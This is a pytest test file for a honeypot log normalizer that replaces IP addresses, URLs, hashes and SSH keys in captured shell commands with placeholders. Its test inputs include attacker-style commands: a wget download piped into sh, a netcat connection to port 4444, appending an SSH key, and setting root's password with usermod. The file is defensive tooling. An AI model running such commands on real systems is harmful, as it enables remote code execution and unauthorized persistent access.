import pytest

from honeylab.normalize import normalize


@pytest.mark.parametrize(("raw", "expected"), [
    ("wget http://203.0.113.5/a.sh; sh a.sh", "wget <URL>; sh a.sh"),
    ("ping -c 1 198.51.100.7", "ping -c 1 <IP>"),
    ("nc 198.51.100.7:4444", "nc <IP>:4444"),
    ("ping6 2001:db8::1", "ping6 <IP>"),
    ("echo d41d8cd98f00b204e9800998ecf8427e", "echo <HASH>"),
    ("echo " + "a1" * 32, "echo <HASH>"),
    ("echo ssh-rsa " + "AAAAB3NzaC1yc2E" * 8 + "== me >> k", "echo ssh-rsa <KEY> me >> k"),
    ("usermod -p '$6$abcdefgh$" + "x/Y1" * 10 + "' root", "usermod -p '<HASH>' root"),
    ("  ls    -la ", "ls -la"),
    ("date +%H:%M:%S", "date +%H:%M:%S"),
    ("echo 12:30:45", "echo 12:30:45"),
    ("cat 999.999.999.999", "cat 999.999.999.999"),
    ("dpkg -i pkg_1.2.3.4.5.deb", "dpkg -i pkg_1.2.3.4.5.deb"),
    ("cat /usr/lib/x86_64-linux-gnu/perl/debian/config/Config2heavy", None),
])
def test_normalize(raw, expected):
    assert normalize(raw) == (raw if expected is None else expected)


def test_idempotent():
    text = normalize("curl http://192.0.2.1/x -o /tmp/x && echo 192.0.2.2")
    assert normalize(text) == text
